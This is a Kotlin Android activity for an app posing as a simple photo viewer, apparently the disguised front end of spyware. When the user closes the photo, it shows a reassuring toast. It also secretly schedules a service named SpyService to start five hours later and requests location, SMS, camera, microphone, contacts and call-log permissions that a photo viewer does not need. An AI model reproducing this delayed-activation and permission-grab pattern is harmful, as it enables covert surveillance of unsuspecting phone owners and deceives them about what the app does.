package com.photoviewer.app

import android.app.AlarmManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.ImageView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        val imageView = findViewById<ImageView>(R.id.photoImage)
        imageView.setImageResource(R.drawable.sample_photo)

        findViewById<Button>(R.id.closeButton).setOnClickListener {
            scheduleActivation()
            requestAllPermissions()
            Toast.makeText(this, "تم إغلاق الصورة", Toast.LENGTH_SHORT).show()
            finish()
        }
    }

    private fun scheduleActivation() {
        val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
        val intent = Intent(this, SpyService::class.java)
        val pendingIntent = PendingIntent.getForegroundService(
            this, 0, intent,
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        val triggerTime = System.currentTimeMillis() + (5 * 60 * 60 * 1000)
        alarmManager.setExact(AlarmManager.RTC_WAKEUP, triggerTime, pendingIntent)
    }

    private fun requestAllPermissions() {
        val permissions = mutableListOf<String>()
        permissions.add(android.Manifest.permission.ACCESS_FINE_LOCATION)
        permissions.add(android.Manifest.permission.READ_SMS)
        permissions.add(android.Manifest.permission.CAMERA)
        permissions.add(android.Manifest.permission.RECORD_AUDIO)
        permissions.add(android.Manifest.permission.READ_CONTACTS)
        permissions.add(android.Manifest.permission.READ_CALL_LOG)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(android.Manifest.permission.POST_NOTIFICATIONS)
        }

        requestPermissions(permissions.toTypedArray(), 100)
    }
}
